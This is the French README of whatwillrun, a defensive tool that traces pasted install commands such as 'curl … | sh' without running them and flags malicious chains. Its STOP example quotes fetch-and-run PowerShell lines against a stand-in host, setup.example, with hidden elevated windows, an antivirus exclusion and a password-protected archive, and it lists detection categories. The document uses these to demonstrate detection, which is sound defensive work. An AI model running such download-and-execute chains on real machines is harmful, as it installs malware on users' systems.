<div align="center">

# whatwillrun

**Voir ce qui va vraiment s'exécuter avant de coller une commande.**

[![PyPI](https://img.shields.io/pypi/v/whatwillrun)](https://pypi.org/project/whatwillrun/) [![Python](https://img.shields.io/pypi/pyversions/whatwillrun)](https://pypi.org/project/whatwillrun/) [![CI](https://github.com/a12-shift/whatwillrun/actions/workflows/ci.yml/badge.svg)](https://github.com/a12-shift/whatwillrun/actions/workflows/ci.yml) [![Licence : MIT](https://img.shields.io/badge/licence-MIT-blue)](LICENSE)

[Installer](#installer) · [Utiliser](#utiliser) · [Ce qu'il repère](#ce-quil-repère) · [Fiabilité](#fiabilité) · [Limites](#limites) · [Vie privée](#vie-privée) · [English](README.md)

<picture>
  <source media="(max-width: 600px)" srcset="docs/demo-phone.fr.svg">
  <img src="docs/demo.fr.svg" width="100%" alt="La caméra tombe dans la commande irm https://setup.example/ps | iex. Dans l'adresse se trouve un script PowerShell chiffré, qui en cache un deuxième, qui lance update.ps1 en administrateur dans une fenêtre cachée. Ce script est chiffré lui aussi : il demande à l'antivirus d'ignorer un dossier et y ouvre 1.exe, un programme inconnu de VirusTotal. Un panneau STOP couvre l'écran, puis les sept étapes et les quatre raisons s'affichent.">
</picture>

<sub>Copie inoffensive d'une vraie campagne, répandue par de faux projets GitHub. Le site n'existe pas et les programmes sont quelques zéros.</sub>

</div>

`irm … | iex` et `curl … | sh` lancent un script que vous n'avez pas lu. Souvent, ce script va en chercher un autre, qui va chercher un programme. whatwillrun suit toute la chaîne sans rien lancer, montre chaque étape et d'où elle vient, puis répond **STOP**, **À VÉRIFIER** ou **RIEN TROUVÉ**.

- Il lit PowerShell, sh, bash et les fichiers batch comme le ferait le vrai interpréteur, mais sur un ordinateur imaginaire.
- Il ouvre le code caché en base64, gzip, XOR ou AES, et les commandes coupées en morceaux pour échapper à une recherche.
- Il accepte une commande, une adresse, un projet GitHub, un fichier ou une empreinte SHA-256.
- Il dit ce qu'il n'a pas pu vérifier, et n'écrit jamais « sûr ».
- Il marche sous Windows, macOS et Linux, en français et en anglais, sans compte ni clé.

## Installer

Avec [uv](https://docs.astral.sh/uv/) ou [pipx](https://pipx.pypa.io/), et Python 3.11 ou plus récent :

```sh
uv tool install whatwillrun
```

```sh
pipx install whatwillrun
```

Pour l'essayer une fois sans l'installer, tapez `uvx whatwillrun`.

## Utiliser

Mettez la commande entre guillemets :

```console
$ whatwillrun "curl -fsSL https://bun.sh/install | bash"
Lecture des adresses trouvées. Leurs propriétaires peuvent voir que quelqu'un regarde (--offline pour l'éviter).
RIEN TROUVÉ. J'ai suivi toutes les étapes et rien n'est ressorti.

Ce qui va s'exécuter
   1. votre commande
   2.   install (script shell)  7,6 Ko
        https://bun.sh/install
   3.     bun (programme)       80 Mo, dans bun-linux-x64.zip
          https://github.com/oven-sh/bun/releases/latest/download/bun-linux-x64.zip
      2 étape(s) de plus dans du code que cette commande n'atteindrait pas

D'où ça vient
  - bun.sh
  - oven-sh/bun : 97 554 étoiles, créé en 2021, propriétaire suivi par 3 869 personnes

Pas vérifié
  - bun : je ne l'ai ni ouvert ni lancé. J'ai seulement comparé son empreinte.
  - VirusTotal n'a pas été consulté : définissez VT_API_KEY (gratuite) pour comparer les empreintes.

À faire
  Ce n'est pas une garantie : vérifiez que l'adresse est bien celle du projet que vous voulez.
```

Avec une commande douteuse, tapez `whatwillrun` tout seul, puis collez la commande quand il la demande. De cette façon, rien de ce qu'elle contient n'atteint votre terminal. Si vous oubliez les guillemets, votre terminal lance ce qui suit le `|`.

<details>
<summary>À quoi ressemble un STOP : la réponse entière à la commande de l'animation</summary>

```text
STOP. Ne lancez pas ça.

Ce qui va s'exécuter
   1. votre commande
   2.   ps (script PowerShell)                       824 o
        https://setup.example/ps
   3.     script PowerShell caché à l'intérieur      185 o
   4.       update.ps1 (script PowerShell)           en administrateur, dans une fenêtre cachée, 848 o
            https://setup.example/encrypted/update.ps1
   5.         script PowerShell caché à l'intérieur  522 o
   6.           7za.exe (programme)                  102 o, inconnu de VirusTotal
                https://setup.example/encrypted/7za.exe
   7.           1.exe (programme)                    214 o, inconnu de VirusTotal, dans 1.zip
                https://setup.example/encrypted/1.zip

Pourquoi
  - contient du code chiffré, avec sa clé, qui est déchiffré puis lancé (étape 2, ligne 1)
      Start-Process powershell -Verb RunAs -WindowStyle Hidden -ArgumentList '-NoProfile', '-Command', 'irm -Uri "https://setup.example/encrypted/update.ps1" -UserAg…
  - demande à l'antivirus d'ignorer un dossier, puis lance un programme depuis ce dossier (étape 5, ligne 8)
      C:\Users\user\AppData\Local\Temp\svc_<?>\7za.exe
  - se lance dans une fenêtre cachée (étape 3, ligne 1)
      irm -Uri "https://setup.example/encrypted/update.ps1" -UserAgent "ai powershell" | iex
  - ouvre une archive dont le mot de passe est dans le script, ce qui aveugle l'antivirus (étape 5, ligne 8)
      https://setup.example/encrypted/1.zip (1)

Bon à savoir
  - demande les droits d'administrateur (étape 3, ligne 1)
      irm -Uri "https://setup.example/encrypted/update.ps1" -UserAgent "ai powershell" | iex

D'où ça vient
  - setup.example

Pas vérifié
  - 6. 7za.exe : je ne l'ai ni ouvert ni lancé, et rien ne garantit ce qu'il contient : https://www.virustotal.com/gui/file/49b33cab77937532fd45e7ad1f43b30522bd249b12bd7206c0f6377416ba4dbe
  - 7. 1.exe : l'archive est protégée, ou d'un genre que je n'ouvre pas

À faire
  Fermez la page qui vous a donné ça. Déjà lancé ? Tapez : whatwillrun --infected
```

</details>

L'outil accepte aussi une adresse, un projet GitHub ou un fichier :

```sh
whatwillrun https://example.com/install.sh
whatwillrun astral-sh/uv
whatwillrun ./setup.ps1
```

### Les trois réponses

| Réponse | Code de sortie | Sens |
|---|:-:|---|
| STOP | 2 | Il fait quelque chose qu'un installateur ordinaire n'a aucune raison de faire. |
| À VÉRIFIER | 1 | Un point est étrange, ou une étape n'a pas pu être suivie. La réponse dit lequel. |
| RIEN TROUVÉ | 0 | Chaque étape a été suivie ou reconnue, et rien n'est ressorti. Ce n'est pas une garantie. |

Le code 3 veut dire que le contrôle lui-même a échoué.

### Options

| Option | Effet |
|---|---|
| `--deep` | Cherche la raison d'une alerte (voir plus bas) |
| `--infected` | Dit quoi faire si vous avez déjà lancé la commande |
| `--json` | Donne le rapport complet en JSON |
| `--offline` | Lit seulement le texte et ne contacte personne |
| `--lang fr`, `--lang en` | Choisit la langue de la réponse (par défaut, celle de votre système) |
| `--shell powershell`, `shell` ou `batch` | Corrige le langage de la commande quand l'outil l'a mal deviné |

### Est-ce une fausse alerte ?

Les antivirus accusent souvent des outils honnêtes. `--deep` regarde si les grands antivirus sont d'accord, si le nom qu'ils donnent est celui du projet lui-même, et si le fichier a été publié par le compte qui publiait déjà les versions précédentes.

```sh
whatwillrun --deep SpecterOps/SharpHound
```

Si tout cela explique l'alerte, le STOP devient À VÉRIFIER, avec l'explication. Il ne devient jamais RIEN TROUVÉ. Ce qui est écrit dans un script, comme un antivirus coupé ou des mots de passe volés, n'est jamais excusé, quel que soit son auteur. Une signature valide ou un bac à sable qui dit « inoffensif » ne comptent pas non plus en sa faveur, parce que j'ai mesuré que des malwares les ont aussi.

### Clés facultatives

Les trois sont gratuites et lues dans l'environnement.

| Variable | Ce qu'elle ajoute |
|---|---|
| `VT_API_KEY` | Ce que les antivirus de [VirusTotal](https://docs.virustotal.com/docs/please-give-me-an-api-key) disent d'un programme |
| `ABUSECH_AUTH_KEY` | La collection de malwares de [MalwareBazaar](https://auth.abuse.ch/), pour un usage non commercial seulement |
| `GITHUB_TOKEN` | Plus de 60 questions par heure à GitHub |

## Ce qu'il repère

| | Par exemple |
|---|---|
| Code caché | chiffré avec sa clé juste à côté, rangé dans une image, envoyé par un serveur DNS, chargé seulement en mémoire |
| Antivirus contourné | antivirus coupé, programme lancé depuis un dossier qu'il a reçu l'ordre d'ignorer, archive dont le mot de passe est dans le script |
| Leurres | faux captchas qui demandent « Windows + R » (ClickFix), noms de site avec des lettres ressemblantes, page qui montre autre chose aux navigateurs |
| Vol | mots de passe, clés ou portefeuilles lus puis envoyés, clavier enregistré, fausse fenêtre de mot de passe |
| Prise de contrôle | contrôle à distance, clé SSH ajoutée pour plus tard, programme qui démarre avec l'ordinateur |
| Dégâts | disque, sauvegardes ou dossiers du système effacés |
| Mauvaise réputation | malware connu, compte GitHub sans aucun passé, signature retirée par celui qui l'avait délivrée |

Les signaux les plus forts donnent STOP à eux seuls. Pour les autres, il en faut deux de genres différents, parce que certains installateurs honnêtes font une de ces choses. La liste complète est dans [docs/signals.md](docs/signals.md) (en anglais).

## Comment ça marche

1. Il retire ce qui cache le texte, comme les caractères invisibles et les lettres d'un autre alphabet.
2. Il lit le script et calcule les variables, les conditions, les fonctions et ce qu'afficheraient `sed`, `grep` ou `awk`.
3. Il va chercher ce que le script serait allé chercher, l'ouvre si c'est encodé ou compressé, et recommence avec.
4. Il compare l'empreinte de chaque programme avec VirusTotal, MalwareBazaar ou le registre gratuit de Team Cymru. Si personne ne connaît le programme, il cherche dans le catalogue de winget le même fichier, ou l'endroit où son éditeur dépose ses programmes.
5. Il pèse les signaux et ce qui manque. Une étape qu'il n'a pas pu suivre interdit la réponse RIEN TROUVÉ.

L'outil ne contient aucun code capable de lancer un programme ou d'écrire un fichier, et un test le vérifie.

## Fiabilité

Voici des premiers essais, sur des commandes et des fichiers que l'outil n'avait jamais rencontrés. Pour les programmes et les malwares, il n'a reçu que l'empreinte :

| | Nombre | STOP | À VÉRIFIER | RIEN TROUVÉ |
|---|--:|--:|--:|--:|
| Commandes d'installation de projets connus | 62 | 1 | 19 | 42 |
| Programmes officiels, avec les clés | 115 | 2 | 39 | 74 |
| Installateurs Windows officiels, sans clé | 100 | 0 | 42 | 58 |
| Copies inoffensives d'attaques connues | 55 | 11 | 34 | 10 |
| Malwares déjà publiés, avec les clés | 135 | 71 | 63 | 1 |
| Malwares des deux derniers jours, sans clé | 100 | 7 | 93 | 0 |

Ses erreurs : une fausse alerte sur winutil, trois installateurs à RIEN TROUVÉ alors qu'il avait manqué une étape, et onze pièges qu'il n'a pas vus. Je les ai corrigées. Sur les mêmes listes, plus rien de malveillant ne reçoit RIEN TROUVÉ, et deux programmes officiels que beaucoup d'antivirus signalent reçoivent encore STOP. Ces résultats corrigés sont flatteurs : avec un script que l'outil n'a jamais rencontré, attendez-vous plutôt à ceux du tableau.

Quand personne ne connaît encore un programme, la meilleure réponse possible est À VÉRIFIER.

La méthode, les résultats corrigés et chaque erreur sont dans [docs/measures.md](docs/measures.md) (en anglais). Pour refaire la mesure des attaques, clonez le projet et lancez `uv run python bench/run.py attacks`. Elle ne contacte aucun site et prend une seconde.

## Limites

- Il n'ouvre pas les programmes. Si le seul problème est dans un `.exe` tout neuf, vous lirez « inconnu de VirusTotal », ce qui est une raison d'attendre et rien de plus.
- Il nomme les paquets npm, pip, winget et Docker sans les ouvrir.
- En Python, JavaScript et VBScript, il cherche seulement des signes connus.
- Il fait confiance au site d'un éditeur que winget connaît depuis un an. Si ce site a été piraté ce matin, le nouveau fichier a l'air normal. La réponse le précise.
- Il ne reconnaît pas toutes les copies d'un projet connu. `--deep` vous prévient quand un projet reprend le nom d'un autre bien plus connu, mais une copie peut choisir un autre nom.
- Un site peut envoyer une page à l'outil et une autre à vous. L'outil demande deux fois, comme la commande puis comme un navigateur, et il vous prévient si les réponses diffèrent, mais un attaquant soigneux peut encore choisir selon le pays ou l'heure.

## Vie privée

Il n'y a pas de statistiques, et rien n'est écrit sur votre disque. VirusTotal, MalwareBazaar et Team Cymru reçoivent des empreintes, jamais de fichier. Les sites de la commande sont vraiment contactés, donc le propriétaire d'un piège peut voir que quelqu'un l'a regardé. `--offline` ne contacte personne.

<details>
<summary>Qui est contacté, avec quoi et quand</summary>

| Qui | Ce qu'il reçoit | Quand |
|---|---|---|
| Les sites écrits dans la commande et dans ses scripts | Une demande ordinaire, avec votre adresse IP et le nom du programme qui l'aurait faite (PowerShell, curl, un navigateur) | Toujours, sauf avec `--offline` |
| GitHub | Le nom des projets rencontrés en chemin. Avec `--deep`, une recherche des projets du même nom | Pareil |
| VirusTotal | Des empreintes, jamais de fichier | Seulement si vous définissez `VT_API_KEY` |
| [MalwareBazaar](https://bazaar.abuse.ch/), une collection de malwares | Les empreintes des programmes, jamais de fichier | Seulement si vous définissez `ABUSECH_AUTH_KEY`, quand VirusTotal n'a pas déjà reconnu un malware |
| [Team Cymru](https://hash.cymru.com/), par le DNS de Cloudflare | Les empreintes des programmes, jamais de fichier | Quand VirusTotal n'a pas de clé, plus de réponse pour la journée, ou n'a jamais vu le fichier |
| [winget](https://github.com/microsoft/winget-pkgs), le catalogue de Microsoft | Un téléchargement de son index (4 Mo), puis les fiches de quatre logiciels au plus dont le nom ressemble. GitHub dit depuis quand une fiche existe | Quand aucun antivirus ne signale un programme et que rien ne le garantit |

</details>

## Plugin Claude Code

Le dépôt est aussi un plugin. Il demande à Claude de contrôler une commande avant de vous proposer de la lancer, et quand vous demandez « je peux installer ça ? ». Claude peut rendre la réponse plus sévère, jamais plus douce.

```text
/plugin marketplace add a12-shift/whatwillrun
/plugin install whatwillrun@whatwillrun
```

## Projets voisins

J'ai cherché un outil qui accepte n'importe quelle commande et la suive jusqu'au bout, et je ne l'ai pas trouvé. Ceux-ci font un travail proche :

- [GuardDog](https://github.com/DataDog/guarddog) regarde dans les paquets PyPI et npm.
- [SkillSpector](https://github.com/NVIDIA/SkillSpector), [agent-scan](https://github.com/snyk/agent-scan), [skill-scanner](https://github.com/cisco-ai-defense/skill-scanner) et [repo-forensics](https://github.com/alexgreensh/repo-forensics) lisent les skills d'agents et les serveurs MCP.
- [lurecheck](https://github.com/sadougu/lurecheck) reconnaît les faux projets GitHub.
- [aeppo](https://github.com/emanuellzoe/aeppo) examine un projet avant que vous l'ouvriez, et ce qui est déjà installé.

## Contribuer

Une réponse fausse est ce que vous pouvez m'envoyer de plus utile : [ouvrez un ticket](https://github.com/a12-shift/whatwillrun/issues/new/choose) avec la commande. [CONTRIBUTING.md](CONTRIBUTING.md) explique comment préparer le projet et comment le code est rangé. Si vous avez trouvé une façon de tromper l'outil, lisez d'abord [SECURITY.md](SECURITY.md).

## Licence

[MIT](LICENSE). Les images utilisent la police JetBrains Mono, sous [Open Font License](docs/font-license.txt).
